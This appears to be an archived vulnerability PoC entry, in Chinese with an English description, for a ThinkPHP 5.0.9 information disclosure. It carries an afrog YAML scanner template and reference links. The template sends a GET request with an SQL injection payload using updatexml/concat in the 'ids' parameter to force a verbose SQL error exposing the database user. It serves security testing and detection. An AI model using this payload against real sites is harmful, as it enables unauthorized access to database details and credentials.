---
title: 'thinkphp-509-information-disclosure: ThinkPHP 5.0.9 Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/thinkphp-509-information-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/g5mGLD-KnZjMuzOCPJ3FOZbBs5U1T9LUe5kCCaiWxJ7lKduV_tAcrb9vQ4GIThRVanQmgR_TS1NhMAqTNcMAKlm02BoMOldGmlqMgAmhlhNA
references:
- https://docs.escape.tech/documentation/reference/vulnerabilities/thinkphp_509_information_disclosure/
- https://beaglesecurity.com/blog/vulnerability/thinkphp-5-0-9-information-disclosure.html
- https://s4e.io/tools/thinkphp-information-disclosure
- https://github.com/StarCrossPortal/scalpel/wiki
- https://github.com/sobinge/nuclei-templates
- https://nvd.nist.gov/vuln/detail/CVE-2022-25481
- https://github.com/Lyther/VulnDiscover/blob/master/Web/ThinkPHP_InfoLeak.md
---

# thinkphp-509-information-disclosure: ThinkPHP 5.0.9 Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g5mGLD-KnZjMuzOCPJ3FOZbBs5U1T9LUe5kCCaiWxJ7lKduV_tAcrb9vQ4GIThRVanQmgR_TS1NhMAqTNcMAKlm02BoMOldGmlqMgAmhlhNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Verbose SQL error message reveals sensitive information including database credentials.

## PoC

```yaml
id: thinkphp-509-information-disclosure

info:
  name: ThinkPHP 5.0.9 Information Disclosure
  author: dr_set
  severity: high
  verified: false
  description: |-
    Verbose SQL error message reveals sensitive information including database credentials.
  reference:
    - https://github.com/vulhub/vulhub/tree/0a0bc719f9a9ad5b27854e92bc4dfa17deea25b4/thinkphp/in-sqlinjection
  tags: thinkphp,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: "/index.php?ids[0,updatexml(0,concat(0xa,user()),0)]=1"
    expression: response.body.bcontains(b'SQLSTATE') && response.body.bcontains(b'XPATH syntax error')
expression: r0()
```

独立文件：[`pocs/2025/2025_thinkphp-509-information-disclosure-thinkphp-5-0-9-information-disclosure.yaml`](../../pocs/2025/2025_thinkphp-509-information-disclosure-thinkphp-5-0-9-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/thinkphp-509-information-disclosure.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/thinkphp_509_information_disclosure/
- https://beaglesecurity.com/blog/vulnerability/thinkphp-5-0-9-information-disclosure.html
- https://s4e.io/tools/thinkphp-information-disclosure
- https://github.com/StarCrossPortal/scalpel/wiki
- https://github.com/sobinge/nuclei-templates
- https://nvd.nist.gov/vuln/detail/CVE-2022-25481
- https://github.com/Lyther/VulnDiscover/blob/master/Web/ThinkPHP_InfoLeak.md
